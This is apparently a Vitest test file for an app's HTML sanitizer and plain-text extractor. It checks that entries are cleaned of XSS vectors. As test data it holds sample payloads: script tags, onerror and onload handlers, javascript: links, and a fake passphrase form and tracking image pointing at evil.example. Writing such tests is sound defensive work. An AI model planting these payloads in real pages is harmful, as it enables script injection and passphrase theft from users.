import { describe, it, expect, vi, afterEach } from 'vitest'
import { sanitizeEntryHtml, htmlToPlainText } from '../sanitizeHtml'

describe('sanitizeEntryHtml', () => {
  it('keeps normal entry formatting', () => {
    const html = '<p>Hello <strong>bold</strong> <em>it</em></p><ul><li>one</li></ul>'
    expect(sanitizeEntryHtml(html)).toBe(html)
  })

  it('removes scripts, event handlers and javascript links', () => {
    const html =
      '<p>ok</p><script>alert(1)</script><img src="x" onerror="alert(2)">' +
      '<a href="javascript:alert(3)">link</a><svg onload="alert(4)"></svg>' +
      '<iframe src="https://evil.example"></iframe>'
    const out = sanitizeEntryHtml(html)
    expect(out).toContain('<p>ok</p>')
    expect(out).not.toMatch(/script|onerror|onload|javascript:|iframe/i)
  })

  it('leaves nothing that could imitate the app or call a server', () => {
    const out = sanitizeEntryHtml(
      '<style>body{display:none}</style><div class="fixed inset-0" style="position:fixed">' +
        '<form action="https://evil.example"><input name="passphrase"><button>Unlock</button></form>' +
        '</div><img src="https://evil.example/t.png"><p>kept</p>',
    )
    expect(out).toBe('<div>Unlock</div><p>kept</p>')
  })

  it('keeps what the editor can write', () => {
    const html =
      '<h2>a</h2><ol start="3"><li><p>b</p></li></ol><blockquote><p><s>c</s> <u>d</u></p></blockquote>' +
      '<pre><code>e</code></pre><hr><p><a rel="noopener" href="https://example.com">f</a><br></p>'
    expect(sanitizeEntryHtml(html)).toBe(html)
  })

  it('returns an empty string for missing content', () => {
    expect(sanitizeEntryHtml(undefined)).toBe('')
    expect(sanitizeEntryHtml('')).toBe('')
  })
})

describe('htmlToPlainText', () => {
  afterEach(() => {
    delete (window as unknown as Record<string, unknown>).__xss
  })

  it('extracts text content', () => {
    expect(htmlToPlainText('<p>Hello <b>world</b></p>')).toBe('Hello world')
    expect(htmlToPlainText(undefined)).toBe('')
  })

  it('does not run handlers from the content', async () => {
    const spy = vi.fn()
    ;(window as unknown as Record<string, unknown>).__xss = spy
    htmlToPlainText('<img src="x" onerror="window.__xss()"><p>text</p>')
    await new Promise((r) => setTimeout(r, 20))
    expect(spy).not.toHaveBeenCalled()
  })
})
